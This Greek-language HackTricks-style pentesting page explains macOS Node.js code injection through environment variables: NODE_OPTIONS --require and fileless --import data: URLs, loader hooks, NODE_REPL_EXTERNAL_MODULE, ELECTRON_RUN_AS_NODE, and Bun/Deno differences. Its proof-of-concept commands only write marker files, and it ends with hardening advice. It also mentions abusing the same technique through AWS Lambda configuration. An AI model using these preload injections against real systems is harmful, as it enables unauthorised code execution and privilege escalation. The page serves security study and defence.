# <span class="translation-source-anchor" id="macos-nodejs-applications-injection"></span>Εγχύσεις σε εφαρμογές Node.js στο macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Επισκόπηση

Αν ένας εισβολέας μπορεί να ελέγξει το περιβάλλον μιας διεργασίας που τελικά εκκινεί το **Node.js** (είτε απευθείας το δυαδικό αρχείο `node` είτε οποιοδήποτε CLI βασίζεται στο Node, όπως τα `npm`, `npx`, `yarn`, `pnpm`, `eslint`, `tsc`, `next`, …), αρκετές μεταβλητές περιβάλλοντος κάνουν το περιβάλλον εκτέλεσης να **φορτώνει και να εκτελεί JavaScript που ελέγχεται από τον εισβολέα πριν εκτελεστεί το πρόγραμμα-στόχος**. Αυτό αποτελεί πρωτογενή δυνατότητα εκτέλεσης κώδικα, αντίστοιχη με τις οικογένειες `PERL5OPT`/`RUBYOPT`/`_JAVA_OPTIONS` για άλλα περιβάλλοντα εκτέλεσης.

Ο προφορτωμένος κώδικας εκτελείται **στην ίδια διεργασία** , με το ίδιο uid, περιβάλλον, περιγραφείς αρχείων και δικαιώματα με το θύμα, επομένως αποτελεί καθαρό διάνυσμα έγχυσης/κλιμάκωσης προνομίων κάθε φορά που μια διεργασία με υψηλότερα προνόμια εκκινεί το Node με κληρονομημένο περιβάλλον ή περιβάλλον επηρεασμένο από τον εισβολέα.

## <span class="translation-source-anchor" id="node_options----require-file-backed"></span>`NODE_OPTIONS` — `--require` (με αρχείο)

Το `NODE_OPTIONS` αναλύεται σαν το περιεχόμενό του να ήταν πρόσθετες σημαίες γραμμής εντολών. Η σημαία `--require` (`-r`) προφορτώνει μια λειτουργική μονάδα CommonJS **πριν** από το σημείο εισόδου, επομένως ο κώδικας ανώτατου επιπέδου της εκτελείται πρώτος.<sup>[[1]](#references)</sup>

```bash
# Target script
echo "console.log('target script ran')" > /tmp/victim.js

# Attacker-controlled preload module
echo "require('fs').writeFileSync('/tmp/node-require-executed','x'); console.log('[require preload]')" > /tmp/preload.js

NODE_OPTIONS="--require /tmp/preload.js" node /tmp/victim.js
# [require preload]
# target script ran
```

## <span class="translation-source-anchor" id="node_options----import-with-a-data-url-fileless"></span>`NODE_OPTIONS` — `--import` με URL `data:` (χωρίς αρχείο)

Από το **Node 20.6** , η σημαία `--import` δέχεται URL `data:text/javascript,<code>`, επιτρέποντάς σας να προφορτώσετε κώδικα JavaScript ES module **ενσωματωμένο, χωρίς αρχείο στον δίσκο ή κατάλογο λειτουργικών μονάδων**. Ο κώδικας πρέπει να είναι **πλήρως κωδικοποιημένος ως URL** (ένα μη κωδικοποιημένο κενό ή το `#` περικόπτει το URL data και προκαλεί `SyntaxError`).<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# Build a fully URL-encoded data: URL payload
node -e 'const js="import(\"fs\").then(f=>f.writeFileSync(\"/tmp/node-import-executed\",\"x\"));console.log(\"[import preload]\")"; console.log("data:text/javascript,"+encodeURIComponent(js))' > /tmp/dataurl.txt

NODE_OPTIONS="--import $(cat /tmp/dataurl.txt)" node /tmp/victim.js
# [import preload]
# target script ran
```

Αυτή είναι η τεχνική που έχει χρησιμοποιηθεί καταχρηστικά στο cloud, π.χ. με την έγχυση του `NODE_OPTIONS` στη διαμόρφωση μιας συνάρτησης AWS Lambda (`lambda:UpdateFunctionConfiguration`, χωρίς να απαιτείται `iam:PassRole`), ώστε να εκτελεστεί κώδικας με τον ρόλο εκτέλεσης.

> [!TIP]
> `NODE_OPTIONS` **δεν μπορεί** να εκτελέσει κώδικα απευθείας: σημαίες όπως οι `--eval`/`-e`, `-p` ή μια διαδρομή σε σκριπτ απορρίπτονται ρητά (`node: --eval is not allowed in NODE_OPTIONS`). Χρησιμοποιήστε τις σημαίες `--require`/`--import` για να υποδείξετε τον κώδικα.

## <span class="translation-source-anchor" id="node_options--custom-loaders--other-startup-flags"></span>`NODE_OPTIONS` — προσαρμοσμένοι φορτωτές / άλλες σημαίες εκκίνησης

Το `NODE_OPTIONS` αναγνωρίζει επίσης άλλες σημαίες που επηρεάζουν την εκκίνηση και έχουν ως παρενέργεια την εκτέλεση κώδικα του εισβολέα, για παράδειγμα ένα άγκιστρο φορτωτή ESM:

```bash
# Node >= 20.6 (loader hooks run in a separate thread)
NODE_OPTIONS="--import ./hooks.mjs" node app.mjs
# Older Node
NODE_OPTIONS="--experimental-loader ./hooks.mjs" node app.mjs
```

Οποιοσδήποτε εκκινητής που βασίζεται στο Node και εκκινεί μια θυγατρική διεργασία `node` συνήθως **μεταβιβάζει το `NODE_OPTIONS`**, επομένως η έγχυσή του μία φορά μπορεί να επηρεάσει ολόκληρη την αλυσίδα εργαλείων (`npm run …`, `npx`, εργαλεία κατασκευής, εκτελεστές δοκιμών, διακομιστές γλωσσικών υπηρεσιών).

## `NODE_REPL_EXTERNAL_MODULE`

Όταν το Node εκκινεί ένα **διαδραστικό REPL** , φορτώνει τη λειτουργική μονάδα που ονομάζεται `NODE_REPL_EXTERNAL_MODULE`, εκτελώντας τον κώδικα ανώτατου επιπέδου της. Αυτό είναι χρήσιμο όταν το θύμα εκκινεί ένα διαδραστικό κέλυφος `node`/`node -i` (εργαλεία ανάπτυξης, κονσόλες συντήρησης).<sup>[[3]](#references)</sup>

```bash
echo "require('fs').writeFileSync('/tmp/node-repl-executed','x'); module.exports={};" > /tmp/replmod.js
printf '.exit\n' | NODE_REPL_EXTERNAL_MODULE=/tmp/replmod.js node -i
ls -la /tmp/node-repl-executed
```

> [!WARNING]
> `NODE_REPL_EXTERNAL_MODULE` **αγνοείται** σκόπιμα όταν χρησιμοποιείται η προστασία [`kDisableNodeOptionsEnv`](https://nodejs.org/api/cli.html) για την εκκίνηση θυγατρικής διεργασίας, αλλά ένα διαδραστικό REPL που εκκινείται απευθείας την αναγνωρίζει.

## Electron (`ELECTRON_RUN_AS_NODE`)

Οι εφαρμογές Electron εκθέτουν ξανά ολόκληρο το περιβάλλον εκτέλεσης Node όταν εκκινούνται με **`ELECTRON_RUN_AS_NODE=1`**, οπότε ισχύουν όλα τα παραπάνω διανύσματα `NODE_OPTIONS` για το δυαδικό αρχείο Electron (που συχνά είναι υπογεγραμμένο/διαθέτει δικαιώματα). Δείτε:

{{#ref}}
macos-electron-applications-injection.md
{{#endref}}

## <span class="translation-source-anchor" id="other-js-runtimes"></span>Άλλα περιβάλλοντα εκτέλεσης JS

- Το **Bun** διαβάζει το `NODE_OPTIONS` για λόγους συμβατότητας και υποστηρίζει τη δική του σημαία `--preload` (ρυθμιζόμενη μέσω του `bunfig.toml`).
- Το **Deno** δεν αναγνωρίζει το `NODE_OPTIONS`· απαιτεί ρητές σημαίες (`--import`, `--preload`), επομένως δεν είναι ευάλωτο σε κληρονομημένο `NODE_OPTIONS`.

Να επιβεβαιώνετε πάντα το ακριβές runtime και την έκδοση, καθώς οι αποδεκτές σημαίες αλλάζουν από έκδοση σε έκδοση.

## <span class="translation-source-anchor" id="hardening"></span>Ενίσχυση ασφάλειας

- Αφαιρέστε τα `NODE_OPTIONS`, `NODE_REPL_EXTERNAL_MODULE` και `ELECTRON_RUN_AS_NODE` από το περιβάλλον πριν από την εκκίνηση του Node από περιβάλλον με περισσότερα προνόμια· δημιουργείτε θυγατρικές διεργασίες με καθαρισμένο περιβάλλον.
- Αντιμετωπίζετε τη δυνατότητα ορισμού του περιβάλλοντος ενός στόχου (έγχυση διαμόρφωσης, `launchd`/`launchctl setenv`, plist/`EnvironmentVariables`, μεταβλητές CI, διαμόρφωση Lambda/container) ως ισοδύναμη με εκτέλεση κώδικα σε κάθε διεργασία Node που εκκινεί.
- Παρακολουθείτε την εκτέλεση διεργασιών για αυτές τις μεταβλητές, όπως ακριβώς το [Shield](https://github.com/theevilbit/Shield) ειδοποιεί για το `ELECTRON_RUN_AS_NODE` και τις μεταβλητές έγχυσης dyld.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Τεκμηρίωση CLI του Node.js — `NODE_OPTIONS`, `--require`, `--import`](https://nodejs.org/api/cli.html#node_optionsoptions)
- [2] [ESM του Node.js — `--import` και URL `data:`](https://nodejs.org/api/esm.html#data-imports)
- [3] [REPL του Node.js — `NODE_REPL_EXTERNAL_MODULE`](https://nodejs.org/api/repl.html#environment-variable-options)

{{#include ../../../banners/hacktricks-training.md}}
